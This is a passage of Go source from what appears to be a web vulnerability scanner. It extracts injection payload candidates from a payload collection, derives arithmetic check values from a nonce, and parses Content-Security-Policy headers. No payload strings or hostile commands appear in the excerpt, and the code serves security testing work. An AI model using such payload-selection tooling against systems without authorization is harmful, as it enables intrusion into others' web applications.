			if !h.IsWordlist && !inFence && !strings.ContainsAny(tr, "<>{}$'\"=()/;") {
				continue
			}
			if len(tr) > 320 || seen[tr] {
				continue
			}
			seen[tr] = true
			out = append(out, AdaptiveCandidate{
				Payload:        tr,
				Technique:      "patt_extracted:" + h.Slug,
				Context:        h.Category,
				ConstraintsMet: true,
			})
			added++
			if added >= maxPerHit {
				break
			}
		}
	}
	return out
}

func deriveArithmeticFactors(nonce string) (int, int) {
	a, b := 313, 419
	for i := 0; i < len(nonce); i++ {
		if i%2 == 0 {
			a += int(nonce[i])
		} else {
			b += int(nonce[i])
		}
	}
	return a, b
}

func parseCSPDirectives(cspHeader string) map[string]string {
	out := map[string]string{}
	for _, seg := range strings.Split(strings.ToLower(cspHeader), ";") {
		seg = strings.TrimSpace(seg)
		if seg == "" {
			continue
		}
		parts := strings.Fields(seg)
		if len(parts) == 0 {
			continue
		}
		out[parts[0]] = strings.Join(parts[1:], " ")
	}
	return out
}
